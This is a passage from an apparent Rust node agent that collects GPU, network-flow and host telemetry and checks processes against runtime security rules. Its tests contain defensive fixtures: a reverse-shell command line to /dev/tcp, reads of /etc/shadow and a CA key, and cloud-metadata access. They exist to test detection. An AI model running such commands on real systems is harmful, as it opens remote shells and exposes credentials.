        (0x10de, 0x20b5) => "NVIDIA A100 PCIe 80GB".to_string(),
        (0x10de, 0x20f1) => "NVIDIA A100 PCIe 40GB".to_string(),
        (0x10de, 0x2236) => "NVIDIA A10".to_string(),
        (0x10de, 0x1eb8) => "NVIDIA T4".to_string(),
        (0x10de, 0x2684) => "NVIDIA GeForce RTX 4090".to_string(),
        (0x10de, 0x2704) => "NVIDIA GeForce RTX 4080".to_string(),
        (0x10de, 0x2b85) => "NVIDIA GeForce RTX 5090".to_string(),
        (0x10de, 0x2901) => "NVIDIA B200".to_string(),
        (0x10de, id) => format!("NVIDIA GPU (0x{id:04x})"),
        (0x1002, 0x74a1) => "AMD Instinct MI300X".to_string(),
        (0x1002, 0x74a0) => "AMD Instinct MI300A".to_string(),
        (0x1002, 0x74a9) => "AMD Instinct MI325X".to_string(),
        (0x1002, 0x740f) => "AMD Instinct MI210".to_string(),
        (0x1002, 0x7408) => "AMD Instinct MI250X".to_string(),
        (0x1002, 0x744c) => "AMD Radeon RX 7900 XTX".to_string(),
        (0x1002, id) => format!("AMD GPU (0x{id:04x})"),
        (0x8086, 0x0bd5) => "Intel Data Center GPU Max 1550".to_string(),
        (0x8086, 0x56a0) => "Intel Arc A770".to_string(),
        (0x8086, 0x56c0) => "Intel Data Center GPU Flex 170".to_string(),
        (0x8086, id) => format!("Intel GPU (0x{id:04x})"),
        (v, id) => format!("GPU 0x{v:04x}:0x{id:04x}"),
    }
}

fn read_hwmon_metrics(dev_dir: &Path) -> (Option<f32>, Option<f32>, Option<f32>, Option<u8>) {
    let hwmon_root = dev_dir.join("hwmon");
    let Ok(entries) = fs::read_dir(&hwmon_root) else {
        return (None, None, None, None);
    };
    let mut dirs: Vec<_> = entries
        .flatten()
        .map(|e| e.path())
        .filter(|p| {
            p.file_name()
                .and_then(|n| n.to_str())
                .is_some_and(|n| n.starts_with("hwmon"))
        })
        .collect();
    dirs.sort();

    let mut temp_c = None;
    let mut power_w = None;
    let mut power_cap_w = None;
    let mut fan_pct = None;

    for dir in dirs {
        if temp_c.is_none()
            && let Some(mdeg) = read_u64_file(&dir.join("temp1_input"))
        {
            temp_c = Some(mdeg as f32 / 1000.0);
        }
        if power_w.is_none()
            && let Some(uw) = read_u64_file(&dir.join("power1_average"))
                .or_else(|| read_u64_file(&dir.join("power1_input")))
        {
            power_w = Some(uw as f32 / 1_000_000.0);
        }
        if power_cap_w.is_none()
            && let Some(uw) = read_u64_file(&dir.join("power1_cap"))
        {
            power_cap_w = Some(uw as f32 / 1_000_000.0);
        }
        if fan_pct.is_none()
            && let Some(pwm) = read_u64_file(&dir.join("pwm1"))
        {
            let pct = ((pwm.min(255) * 100 + 127) / 255) as u8;
            fan_pct = Some(pct);
        }
    }
    (temp_c, power_w, power_cap_w, fan_pct)
}

fn read_drm_metrics(dev_dir: &Path) -> (Option<u64>, Option<u64>, Option<u8>) {
    let mut candidate_dirs = vec![dev_dir.to_path_buf()];
    if let Ok(entries) = fs::read_dir(dev_dir.join("drm")) {
        let mut cards: Vec<_> = entries
            .flatten()
            .map(|e| e.path())
            .filter(|p| {
                p.file_name()
                    .and_then(|n| n.to_str())
                    .is_some_and(|n| n.starts_with("card"))
            })
            .collect();
        cards.sort();
        for card in cards {
            candidate_dirs.push(card.join("device"));
            candidate_dirs.push(card);
        }
    }

    let mut vram_used = None;
    let mut vram_total = None;
    let mut busy_pct = None;

    for dir in candidate_dirs {
        if vram_used.is_none()
            && let Some(bytes) = read_u64_file(&dir.join("mem_info_vram_used"))
        {
            vram_used = Some(bytes / (1024 * 1024));
        }
        if vram_total.is_none()
            && let Some(bytes) = read_u64_file(&dir.join("mem_info_vram_total"))
        {
            vram_total = Some(bytes / (1024 * 1024));
        }
        if busy_pct.is_none()
            && let Some(pct) = read_u64_file(&dir.join("gpu_busy_percent"))
        {
            busy_pct = Some(pct.min(100) as u8);
        }
    }
    (vram_used, vram_total, busy_pct)
}

/// Discovers GPU and accelerator PCI devices under `sys_pci` (`/sys/bus/pci/devices`) and reads
/// bound kernel driver, hwmon thermal/power/fan sensors, and DRM VRAM/utilization metrics.
pub fn collect_gpu_telemetry_from_sysfs(sys_pci: &Path) -> Vec<GpuTelemetrySample> {
    let Ok(entries) = fs::read_dir(sys_pci) else {
        return Vec::new();
    };
    let mut samples = Vec::new();
    for entry in entries.flatten() {
        let dev_dir = entry.path();
        if !dev_dir.is_dir() {
            continue;
        }
        let Some(class_raw) = fs::read_to_string(dev_dir.join("class"))
            .ok()
            .and_then(|s| parse_hex_u32(&s))
        else {
            continue;
        };
        let base_subclass = if class_raw > 0xffff {
            (class_raw >> 8) & 0xffff
        } else {
            class_raw
        };
        // 0x0300 = VGA controller, 0x0302 = 3D controller (datacenter GPUs), 0x1200 = Processing accelerator.
        if !matches!(base_subclass, 0x0300 | 0x0302 | 0x1200) {
            continue;
        }

        let vendor_id = fs::read_to_string(dev_dir.join("vendor"))
            .ok()
            .and_then(|s| parse_hex_u32(&s))
            .unwrap_or(0);
        let device_id = fs::read_to_string(dev_dir.join("device"))
            .ok()
            .and_then(|s| parse_hex_u32(&s))
            .unwrap_or(0);
        let bdf = entry.file_name().to_string_lossy().into_owned();
        let driver = fs::read_link(dev_dir.join("driver"))
            .ok()
            .and_then(|p| p.file_name().map(|n| n.to_string_lossy().into_owned()))
            .unwrap_or_else(|| "unbound".to_string());

        let (temp_celsius, power_watts, power_limit_watts, fan_pct) = read_hwmon_metrics(&dev_dir);
        let (vram_used_mib, vram_total_mib, utilization_pct) = read_drm_metrics(&dev_dir);

        samples.push(GpuTelemetrySample {
            bdf,
            vendor: gpu_vendor_name(vendor_id),
            model: gpu_model_name(vendor_id, device_id),
            driver,
            temp_celsius,
            power_watts,
            power_limit_watts,
            vram_used_mib,
            vram_total_mib,
            utilization_pct,
            fan_pct,
        });
    }
    samples.sort_by(|a, b| a.bdf.cmp(&b.bdf));
    samples
}

fn normalize_bdf(bdf: &str) -> String {
    let lower = bdf.trim().to_ascii_lowercase();
    // nvidia-smi prints an 8-hex-digit PCI domain (e.g. "00000000:82:00.0") whereas sysfs uses 4 ("0000:82:00.0").
    if let Some((dom, rest)) = lower.split_once(':')
        && dom.len() == 8
        && dom.starts_with("0000")
    {
        return format!("{}:{rest}", &dom[4..]);
    }
    lower
}

fn parse_opt_f32(s: &str) -> Option<f32> {
    let t = s.trim();
    if t.is_empty() || t.starts_with('[') || t.eq_ignore_ascii_case("N/A") {
        return None;
    }
    t.parse::<f32>().ok()
}

fn parse_opt_u64(s: &str) -> Option<u64> {
    parse_opt_f32(s).map(|v| v.max(0.0).round() as u64)
}

fn parse_opt_u8(s: &str) -> Option<u8> {
    parse_opt_f32(s).map(|v| v.clamp(0.0, 100.0).round() as u8)
}

/// Enriches sysfs NVIDIA GPU samples with CSV output from `nvidia-smi --query-gpu=...`.
pub fn apply_nvidia_smi_csv(samples: &mut [GpuTelemetrySample], csv: &str) {
    for line in csv.lines() {
        let cols: Vec<&str> = line.split(',').map(str::trim).collect();
        if cols.len() < 9 {
            continue;
        }
        let smi_bdf = normalize_bdf(cols[0]);
        let Some(sample) = samples.iter_mut().find(|s| normalize_bdf(&s.bdf) == smi_bdf) else {
            continue;
        };
        if !cols[1].is_empty() {
            sample.model = cols[1].to_string();
        }
        if let Some(t) = parse_opt_f32(cols[2]) {
            sample.temp_celsius = Some(t);
        }
        if let Some(p) = parse_opt_f32(cols[3]) {
            sample.power_watts = Some(p);
        }
        if let Some(lim) = parse_opt_f32(cols[4]) {
            sample.power_limit_watts = Some(lim);
        }
        if let Some(used) = parse_opt_u64(cols[5]) {
            sample.vram_used_mib = Some(used);
        }
        if let Some(total) = parse_opt_u64(cols[6]) {
            sample.vram_total_mib = Some(total);
        }
        if let Some(util) = parse_opt_u8(cols[7]) {
            sample.utilization_pct = Some(util);
        }
        if let Some(fan) = parse_opt_u8(cols[8]) {
            sample.fan_pct = Some(fan);
        }
    }
}

#[cfg(target_os = "linux")]
fn query_nvidia_smi_bounded() -> Option<String> {
    use std::process::{Command, Stdio};
    use std::time::{Duration, Instant};

    let mut child = Command::new("nvidia-smi")
        .args([
            "--query-gpu=pci.bus_id,name,temperature.gpu,power.draw,power.limit,memory.used,memory.total,utilization.gpu,fan.speed",
            "--format=csv,noheader,nounits",
        ])
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .ok()?;

    let deadline = Instant::now() + Duration::from_millis(1500);
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if Instant::now() >= deadline => {
                let _ = child.kill();
                let _ = child.wait();
                return None;
            }
            Ok(None) => std::thread::sleep(Duration::from_millis(25)),
            Err(_) => return None,
        }
    }
    let out = child.wait_with_output().ok()?;
    if out.status.success() {
        Some(String::from_utf8_lossy(&out.stdout).into_owned())
    } else {
        None
    }
}

// ---------------------------------------------------------------------------------------------
// Top-level ObserveCollector
// ---------------------------------------------------------------------------------------------

/// Stateful observability and runtime security collector owned by `kiri-initd`'s Fleet agent.
#[derive(Debug)]
pub struct ObserveCollector {
    config: ObserveConfig,
    flow_collector: Option<CgroupFlowCollector>,
    ebpf_attempted: bool,
    eval_state: SecurityEvalState,
}

impl ObserveCollector {
    /// Creates a new collector configured with `config`.
    pub fn new(config: ObserveConfig) -> Self {
        Self {
            config,
            flow_collector: None,
            ebpf_attempted: false,
            eval_state: SecurityEvalState {
                self_pid: std::process::id(),
                ..Default::default()
            },
        }
    }

    pub fn config(&self) -> &ObserveConfig {
        &self.config
    }

    pub fn ebpf_active(&self) -> bool {
        self.flow_collector.is_some()
    }

    /// Applies updated declarative `[observe]` settings, attaching or detaching eBPF as needed.
    pub fn update_config(&mut self, config: ObserveConfig) {
        if self.config == config {
            return;
        }
        if !config.enabled || !config.ebpf_flows {
            self.flow_collector = None;
            self.ebpf_attempted = false;
        } else if !self.config.ebpf_flows && config.ebpf_flows {
            self.ebpf_attempted = false;
        }
        self.config = config;
    }

    fn ensure_ebpf_attached(&mut self) {
        if !self.config.ebpf_flows || self.flow_collector.is_some() || self.ebpf_attempted {
            return;
        }
        self.ebpf_attempted = true;
        match CgroupFlowCollector::attach_root() {
            Ok(collector) => {
                eprintln!("observe: attached eBPF cgroup_skb flow collector to /sys/fs/cgroup");
                self.flow_collector = Some(collector);
            }
            Err(err) => {
                eprintln!("observe: eBPF flow collector unavailable ({err}); using /proc/net fallback");
            }
        }
    }

    /// Collects one complete [`ObserveSnapshot`] covering host metrics, network flows, GPU
    /// telemetry, and runtime security alerts.
    pub fn collect(
        &mut self,
        hostname: &str,
        machine_id: &str,
        status: &NodeStatus,
        wg_rx: u64,
        wg_tx: u64,
        running_containers: usize,
    ) -> ObserveSnapshot {
        let now = now_epoch_secs();
        self.ensure_ebpf_attached();

        let need_procs = self.config.ebpf_flows || self.config.runtime_security.enabled;
        let procs = if need_procs {
            scan_proc_processes(Path::new("/proc"))
        } else {
            Vec::new()
        };

        let network_flows = if self.config.ebpf_flows {
            let ebpf_entries = self
                .flow_collector
                .as_ref()
                .map(CgroupFlowCollector::snapshot_flows)
                .unwrap_or_default();
            let mut proc_net = Vec::new();
            if let Ok(raw) = fs::read_to_string("/proc/net/tcp") {
                proc_net.extend(parse_proc_net_table(&raw, "tcp"));
            }
            if let Ok(raw) = fs::read_to_string("/proc/net/udp") {
                proc_net.extend(parse_proc_net_table(&raw, "udp"));
            }
            merge_ebpf_and_proc_flows(&ebpf_entries, &proc_net, &procs, now)
        } else {
            Vec::new()
        };

        let gpu_metrics = if self.config.gpu_telemetry {
            #[cfg_attr(not(target_os = "linux"), allow(unused_mut))]
            let mut gpus = collect_gpu_telemetry_from_sysfs(Path::new("/sys/bus/pci/devices"));
            #[cfg(target_os = "linux")]
            if gpus.iter().any(|g| g.driver == "nvidia")
                && let Some(csv) = query_nvidia_smi_bounded()
            {
                apply_nvidia_smi_csv(&mut gpus, &csv);
            }
            gpus
        } else {
            Vec::new()
        };

        let security_alerts = if self.config.runtime_security.enabled {
            self.eval_state.hostname = hostname.to_string();
            self.eval_state.machine_id = machine_id.to_string();
            self.eval_state.self_pid = std::process::id();
            evaluate_processes(
                &self.config.runtime_security,
                &procs,
                &network_flows,
                now,
                &mut self.eval_state,
                sigkill_pid,
            )
        } else {
            Vec::new()
        };

        let flow_rx: u64 = network_flows
            .iter()
            .filter(|f| f.direction == FlowDirection::Ingress)
            .map(|f| f.bytes)
            .sum();
        let flow_tx: u64 = network_flows
            .iter()
            .filter(|f| f.direction == FlowDirection::Egress)
            .map(|f| f.bytes)
            .sum();
        let dropped_packets: u64 = network_flows.iter().map(|f| f.dropped_packets).sum();

        let host_metrics = HostMetricSample {
            epoch_secs: now,
            load_1m: status.telemetry.load_avg[0],
            load_5m: status.telemetry.load_avg[1],
            load_15m: status.telemetry.load_avg[2],
            mem_total_kib: status.telemetry.mem_total_kib,
            mem_used_kib: status
                .telemetry
                .mem_total_kib
                .saturating_sub(status.telemetry.mem_available_kib),
            mem_available_kib: status.telemetry.mem_available_kib,
            rx_bytes: if wg_rx > 0 { wg_rx } else { flow_rx },
            tx_bytes: if wg_tx > 0 { wg_tx } else { flow_tx },
            active_flows: network_flows.len(),
            dropped_packets,
            running_containers,
            uptime_secs: status.telemetry.uptime_secs,
        };

        let ebpf_active = self.ebpf_active();
        let collector_mode = if !self.config.ebpf_flows {
            "disabled".to_string()
        } else if ebpf_active {
            "ebpf-cgroup-skb+proc-net".to_string()
        } else {
            "proc-net".to_string()
        };

        let security_mode = if !self.config.runtime_security.enabled {
            "disabled".to_string()
        } else {
            match self.config.runtime_security.mode {
                RuntimeSecurityMode::Audit => "audit".to_string(),
                RuntimeSecurityMode::Enforce => "enforce".to_string(),
            }
        };

        ObserveSnapshot {
            collected_epoch_secs: now,
            ebpf_active,
            collector_mode,
            security_mode,
            host_metrics,
            network_flows,
            gpu_metrics,
            security_alerts,
            sec_enforced_blocks: self.eval_state.enforced_blocks,
        }
    }
}

// ---------------------------------------------------------------------------------------------
// Unit tests (portable: run cleanly on both macOS and Linux)
// ---------------------------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ebpf::FLOW_DIR_EGRESS;
    use kiri_node_proto::{BootState, HostTelemetry, Slot};

    #[test]
    fn parses_proc_net_tcp_and_udp_tables() {
        let tcp_fixture = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:1D13 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 10001 1 00000000 100 0 0 10 0
   1: 0A002A0A:C822 14002A0A:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 20499 1 00000000 20 4 30 10 -1
";
        let tcp = parse_proc_net_table(tcp_fixture, "tcp");
        assert_eq!(tcp.len(), 2);
        assert_eq!(tcp[0].local_ip, Ipv4Addr::new(127, 0, 0, 1));
        assert_eq!(tcp[0].local_port, 7443);
        assert_eq!(tcp[0].state, 0x0A);
        assert_eq!(tcp[0].inode, 10001);

        assert_eq!(tcp[1].local_ip, Ipv4Addr::new(10, 42, 0, 10));
        assert_eq!(tcp[1].local_port, 51234);
        assert_eq!(tcp[1].remote_ip, Ipv4Addr::new(10, 42, 0, 20));
        assert_eq!(tcp[1].remote_port, 443);
        assert_eq!(tcp[1].state, 0x01);
        assert_eq!(tcp[1].inode, 20499);

        let udp_fixture = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode ref pointer drops
   0: 0A002A0A:AFC8 08080808:0035 01 00000000:00000000 00:00000000 00000000     0        0 30555 2 00000000 0
";
        let udp = parse_proc_net_table(udp_fixture, "udp");
        assert_eq!(udp.len(), 1);
        assert_eq!(udp[0].local_ip, Ipv4Addr::new(10, 42, 0, 10));
        assert_eq!(udp[0].local_port, 45000);
        assert_eq!(udp[0].remote_ip, Ipv4Addr::new(8, 8, 8, 8));
        assert_eq!(udp[0].remote_port, 53);
        assert_eq!(udp[0].proto, "udp");
        assert_eq!(udp[0].inode, 30555);
    }

    #[test]
    fn extracts_container_id_from_cgroup_v1_and_v2_fixtures() {
        assert_eq!(
            extract_container_id_from_cgroup("0::/kiri/web-api\n").as_deref(),
            Some("web-api")
        );
        assert_eq!(
            extract_container_id_from_cgroup(
                "0::/kubepods.slice/kubepods-burstable.slice/kubepods-burstable-pod123.slice/cri-containerd-0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef.scope\n"
            )
            .as_deref(),
            Some("0123456789ab")
        );
        assert_eq!(
            extract_container_id_from_cgroup(
                "12:pids:/docker/abcdef1234567890abcdef1234567890abcdef1234567890abcdef1234567890\n"
            )
            .as_deref(),
            Some("abcdef123456")
        );
        assert_eq!(
            extract_container_id_from_cgroup("0::/system.slice/libpod-deadbeef1234567890deadbeef123456.scope\n")
                .as_deref(),
            Some("deadbeef1234")
        );
        assert_eq!(
            extract_container_id_from_cgroup("0::/kubepods/besteffort/pod999/fedcba9876543210fedcba9876543210\n")
                .as_deref(),
            Some("fedcba987654")
        );
        // Host processes must return None.
        assert_eq!(extract_container_id_from_cgroup("0::/\n"), None);
        assert_eq!(extract_container_id_from_cgroup("0::/init.scope\n"), None);
        assert_eq!(extract_container_id_from_cgroup("0::/system.slice/k3s.service\n"), None);
    }

    #[test]
    fn merges_ebpf_flows_with_proc_net_and_process_attribution() {
        let key = FlowKey {
            src_ip: u32::from_ne_bytes([10, 42, 0, 10]),
            dst_ip: u32::from_ne_bytes([10, 42, 0, 20]),
            src_port: 51234u16.to_be(),
            dst_port: 443u16.to_be(),
            proto: 6,
            direction: FLOW_DIR_EGRESS,
            _pad: 0,
        };
        let val = FlowValue {
            packets: 42,
            bytes: 16384,
            dropped: 0,
        };
        let proc_net = vec![
            ProcNetEntry {
                local_ip: Ipv4Addr::new(10, 42, 0, 10),
                local_port: 51234,
                remote_ip: Ipv4Addr::new(10, 42, 0, 20),
                remote_port: 443,
                state: 0x01,
                inode: 20499,
                proto: "tcp",
            },
            ProcNetEntry {
                local_ip: Ipv4Addr::new(10, 42, 0, 10),
                local_port: 52000,
                remote_ip: Ipv4Addr::new(1, 1, 1, 1),
                remote_port: 53,
                state: 0x01,
                inode: 20500,
                proto: "udp",
            },
        ];
        let procs = vec![ObservedProcess {
            pid: 420,
            comm: "curl".into(),
            container_id: Some("web-api".into()),
            socket_inodes: vec![20499, 20500],
            ..Default::default()
        }];

        let flows = merge_ebpf_and_proc_flows(&[(key, val)], &proc_net, &procs, 1700000000);
        assert_eq!(flows.len(), 2);
        // Sorted by bytes descending: eBPF flow comes first with attributed pid + container_id.
        assert_eq!(flows[0].src_ip, "10.42.0.10");
        assert_eq!(flows[0].dst_ip, "10.42.0.20");
        assert_eq!(flows[0].dst_port, 443);
        assert_eq!(flows[0].packets, 42);
        assert_eq!(flows[0].bytes, 16384);
        assert_eq!(flows[0].pid, 420);
        assert_eq!(flows[0].process_name, "curl");
        assert_eq!(flows[0].container_id.as_deref(), Some("web-api"));
        // Supplemental /proc/net UDP flow also attributed.
        assert_eq!(flows[1].proto, "udp");
        assert_eq!(flows[1].dst_port, 53);
        assert_eq!(flows[1].pid, 420);
    }

    #[test]
    fn evaluates_all_builtin_rules_and_respects_pid1_self_allowlist_and_dedup() {
        let cfg = RuntimeSecurityConfig {
            enabled: true,
            mode: RuntimeSecurityMode::Audit,
            builtin_rules: true,
            rules: Vec::new(),
            allowlist_comms: vec!["approved-diag".into()],
        };
        let procs = vec![
            // PID 1 and self PID must never trigger alerts.
            ObservedProcess {
                pid: 1,
                comm: "insmod".into(),
                open_files: vec!["/etc/shadow".into()],
                ..Default::default()
            },
            ObservedProcess {
                pid: 999, // self_pid
                comm: "bash".into(),
                container_id: Some("c0".into()),
                ..Default::default()
            },
            // Allowlisted process must be skipped.
            ObservedProcess {
                pid: 100,
                comm: "approved-diag".into(),
                open_files: vec!["/etc/shadow".into()],
                ..Default::default()
            },
            // KIRI-SEC-001: interactive shell inside container.
            ObservedProcess {
                pid: 201,
                comm: "bash".into(),
                exe: "/bin/bash".into(),
                container_id: Some("ctr-web".into()),
                ..Default::default()
            },
            // KIRI-SEC-002: sensitive file open.
            ObservedProcess {
                pid: 202,
                comm: "cat".into(),
                open_files: vec!["/var/lib/kiri/pki/ca.key".into()],
                ..Default::default()
            },
            // KIRI-SEC-003: module loading utility.
            ObservedProcess {
                pid: 203,
                comm: "modprobe".into(),
                exe: "/sbin/modprobe".into(),
                ..Default::default()
            },
            // KIRI-SEC-004: ptrace debugger attached.
            ObservedProcess {
                pid: 204,
                comm: "nginx".into(),
                tracer_pid: 555,
                ..Default::default()
            },
            // KIRI-SEC-005: cryptominer / reverse shell.
            ObservedProcess {
                pid: 205,
                comm: "worker".into(),
                cmdline: "sh -c bash -i >& /dev/tcp/1.2.3.4/4444".into(),
                ..Default::default()
            },
            // KIRI-SEC-007: privileged capabilities inside container.
            ObservedProcess {
                pid: 207,
                comm: "app".into(),
                cap_eff: CAP_SYS_ADMIN_BIT | CAP_SYS_PTRACE_BIT,
                container_id: Some("ctr-priv".into()),
                ..Default::default()
            },
        ];
        let flows = vec![
            // KIRI-SEC-006: high-risk port.
            NetworkFlow {
                src_ip: "10.0.0.5".into(),
                src_port: 54321,
                dst_ip: "198.51.100.9".into(),
                dst_port: 3333,
                proto: "tcp".into(),
                direction: FlowDirection::Egress,
                packets: 3,
                bytes: 300,
                dropped_packets: 0,
                pid: 205,
                process_name: "worker".into(),
                container_id: None,
                verdict: FlowVerdict::Allow,
                last_seen_epoch_secs: 1000,
            },
            // KIRI-SEC-006: cloud metadata from container.
            NetworkFlow {
                src_ip: "10.0.0.6".into(),
                src_port: 54322,
                dst_ip: "169.254.169.254".into(),
                dst_port: 80,
                proto: "tcp".into(),
                direction: FlowDirection::Egress,
                packets: 1,
                bytes: 120,
                dropped_packets: 0,
                pid: 207,
                process_name: "app".into(),
                container_id: Some("ctr-priv".into()),
                verdict: FlowVerdict::Allow,
                last_seen_epoch_secs: 1000,
            },
        ];

        let mut state = SecurityEvalState {
            machine_id: "km-test".into(),
            hostname: "node-1".into(),
            self_pid: 999,
            ..Default::default()
        };
        let alerts = evaluate_processes(&cfg, &procs, &flows, 1000, &mut state, |_| true);
        let ids: Vec<&str> = alerts.iter().map(|a| a.rule_id.as_str()).collect();
        for expected in [
            "KIRI-SEC-001",
            "KIRI-SEC-002",
            "KIRI-SEC-003",
            "KIRI-SEC-004",
            "KIRI-SEC-005",
            "KIRI-SEC-006",
            "KIRI-SEC-007",
        ] {
            assert!(ids.contains(&expected), "missing rule {expected} in {ids:?}");
        }
        assert!(alerts.iter().all(|a| a.action == SecurityAction::Alerted));
        assert!(alerts.iter().all(|a| a.pid != 1 && a.pid != 999 && a.pid != 100));
        assert_eq!(state.enforced_blocks, 0);

        // Re-running with the same processes deduplicates every alert.
        let second = evaluate_processes(&cfg, &procs, &flows, 1005, &mut state, |_| true);
        assert!(second.is_empty(), "expected dedup, got {second:?}");
    }

    #[test]
    fn enforce_mode_and_custom_block_rules_kill_matching_processes() {
        let cfg = RuntimeSecurityConfig {
            enabled: true,
            mode: RuntimeSecurityMode::Enforce,
            builtin_rules: true,
            rules: vec![SyscallRuleConfig {
                id: "CUSTOM-001".into(),
                description: "Block curl to forbidden admin port".into(),
                severity: "medium".into(),
                comm_pattern: Some("curl".into()),
                cmdline_pattern: None,
                path_prefix: None,
                dst_port: Some(9090),
                container_only: false,
                action: Some("block".into()),
            }],
            allowlist_comms: Vec::new(),
        };
        let procs = vec![
            ObservedProcess {
                pid: 301,
                comm: "sh".into(),
                container_id: Some("ctr-a".into()),
                ..Default::default()
            },
            ObservedProcess {
                pid: 302,
                comm: "curl".into(),
                cmdline: "curl http://10.0.0.1:9090".into(),
                ..Default::default()
            },
        ];
        let flows = vec![NetworkFlow {
            src_ip: "10.0.0.2".into(),
            src_port: 50000,
            dst_ip: "10.0.0.1".into(),
            dst_port: 9090,
            proto: "tcp".into(),
            direction: FlowDirection::Egress,
            packets: 1,
            bytes: 64,
            dropped_packets: 0,
            pid: 302,
            process_name: "curl".into(),
            container_id: None,
            verdict: FlowVerdict::Allow,
            last_seen_epoch_secs: 2000,
        }];

        let mut killed = Vec::new();
        let mut state = SecurityEvalState {
            machine_id: "km-enforce".into(),
            hostname: "node-2".into(),
            self_pid: 999,
            ..Default::default()
        };
        let alerts = evaluate_processes(&cfg, &procs, &flows, 2000, &mut state, |pid| {
            killed.push(pid);
            true
        });
        assert_eq!(alerts.len(), 2);
        assert_eq!(killed, vec![301, 302]);
        assert!(alerts.iter().all(|a| a.action == SecurityAction::Killed));
        assert_eq!(state.enforced_blocks, 2);
    }

    #[test]
    fn collects_nvidia_and_amd_gpu_telemetry_from_fake_sysfs_tree() {
        let root = std::env::temp_dir().join(format!("kiri-observe-gpu-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);

        // Non-GPU PCI device (Ethernet NIC, class 0x020000): must be ignored.
        let nic = root.join("0000:00:03.0");
        fs::create_dir_all(&nic).unwrap();
        fs::write(nic.join("class"), "0x020000\n").unwrap();
        fs::write(nic.join("vendor"), "0x8086\n").unwrap();
        fs::write(nic.join("device"), "0x100e\n").unwrap();

        // NVIDIA H100 SXM5 (class 0x030200, vendor 0x10de, device 0x2330).
        let nv = root.join("0000:82:00.0");
        let nv_hwmon = nv.join("hwmon/hwmon0");
        fs::create_dir_all(&nv_hwmon).unwrap();
        fs::write(nv.join("class"), "0x030200\n").unwrap();
        fs::write(nv.join("vendor"), "0x10de\n").unwrap();
        fs::write(nv.join("device"), "0x2330\n").unwrap();
        fs::write(nv_hwmon.join("temp1_input"), "62500\n").unwrap();
        fs::write(nv_hwmon.join("power1_average"), "412500000\n").unwrap();
        fs::write(nv_hwmon.join("power1_cap"), "700000000\n").unwrap();
        fs::write(nv_hwmon.join("pwm1"), "128\n").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink("/sys/bus/pci/drivers/nvidia", nv.join("driver")).unwrap();

        // AMD Instinct MI300X (class 0x120000, vendor 0x1002, device 0x74a1) with DRM VRAM metrics.
        let amd = root.join("0000:c1:00.0");
        let amd_hwmon = amd.join("hwmon/hwmon1");
        fs::create_dir_all(&amd_hwmon).unwrap();
        fs::write(amd.join("class"), "0x120000\n").unwrap();
        fs::write(amd.join("vendor"), "0x1002\n").unwrap();
        fs::write(amd.join("device"), "0x74a1\n").unwrap();
        fs::write(amd_hwmon.join("temp1_input"), "54000\n").unwrap();
        fs::write(amd_hwmon.join("power1_input"), "350000000\n").unwrap();
        fs::write(amd.join("mem_info_vram_used"), format!("{}\n", 64u64 * 1024 * 1024 * 1024)).unwrap();
        fs::write(amd.join("mem_info_vram_total"), format!("{}\n", 192u64 * 1024 * 1024 * 1024)).unwrap();
        fs::write(amd.join("gpu_busy_percent"), "87\n").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink("/sys/bus/pci/drivers/amdgpu", amd.join("driver")).unwrap();

        let mut gpus = collect_gpu_telemetry_from_sysfs(&root);
        assert_eq!(gpus.len(), 2);

        assert_eq!(gpus[0].bdf, "0000:82:00.0");
        assert_eq!(gpus[0].vendor, "NVIDIA");
        assert_eq!(gpus[0].model, "NVIDIA H100 SXM5 80GB");
        #[cfg(unix)]
        assert_eq!(gpus[0].driver, "nvidia");
        assert_eq!(gpus[0].temp_celsius, Some(62.5));
        assert_eq!(gpus[0].power_watts, Some(412.5));
        assert_eq!(gpus[0].power_limit_watts, Some(700.0));
        assert_eq!(gpus[0].fan_pct, Some(50));

        assert_eq!(gpus[1].bdf, "0000:c1:00.0");
        assert_eq!(gpus[1].vendor, "AMD");
        assert_eq!(gpus[1].model, "AMD Instinct MI300X");
        #[cfg(unix)]
        assert_eq!(gpus[1].driver, "amdgpu");
        assert_eq!(gpus[1].temp_celsius, Some(54.0));
        assert_eq!(gpus[1].power_watts, Some(350.0));
        assert_eq!(gpus[1].vram_used_mib, Some(65536));
        assert_eq!(gpus[1].vram_total_mib, Some(196608));
        assert_eq!(gpus[1].utilization_pct, Some(87));

        // Verify nvidia-smi CSV enrichment normalizes 8-hex PCI domain and updates fields.
        let smi_csv = "00000000:82:00.0, NVIDIA H100 80GB HBM3, 68, 525.4, 700.0, 40960, 81559, 94, [N/A]\n";
        apply_nvidia_smi_csv(&mut gpus, smi_csv);
        assert_eq!(gpus[0].model, "NVIDIA H100 80GB HBM3");
        assert_eq!(gpus[0].temp_celsius, Some(68.0));
        assert_eq!(gpus[0].power_watts, Some(525.4));
        assert_eq!(gpus[0].vram_used_mib, Some(40960));
        assert_eq!(gpus[0].vram_total_mib, Some(81559));
        assert_eq!(gpus[0].utilization_pct, Some(94));
        assert_eq!(gpus[0].fan_pct, Some(50)); // [N/A] preserves existing hwmon fan reading.

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn collector_produces_snapshot_and_updates_config_cleanly() {
        let mut collector = ObserveCollector::new(ObserveConfig::default());
        let status = NodeStatus {
            hostname: "edge-1".into(),
            image: "Kiri Linux 0.2.0".into(),
            active_slot: Slot::A,
            boot_state: BootState::Committed,
            config_revision: 1,
            ssh_enabled: false,
            break_glass_available: false,
            telemetry: HostTelemetry {
                load_avg: [0.5, 0.25, 0.1],
                mem_total_kib: 1_000_000,
                mem_available_kib: 600_000,
                uptime_secs: 3600,
                ..Default::default()
            },
            workloads: Vec::new(),
        };
        let snap = collector.collect("edge-1", "km-1234", &status, 4096, 8192, 3);
        assert_eq!(snap.security_mode, "audit");
        assert_eq!(snap.host_metrics.mem_used_kib, 400_000);
        assert_eq!(snap.host_metrics.rx_bytes, 4096);
        assert_eq!(snap.host_metrics.tx_bytes, 8192);
        assert_eq!(snap.host_metrics.running_containers, 3);
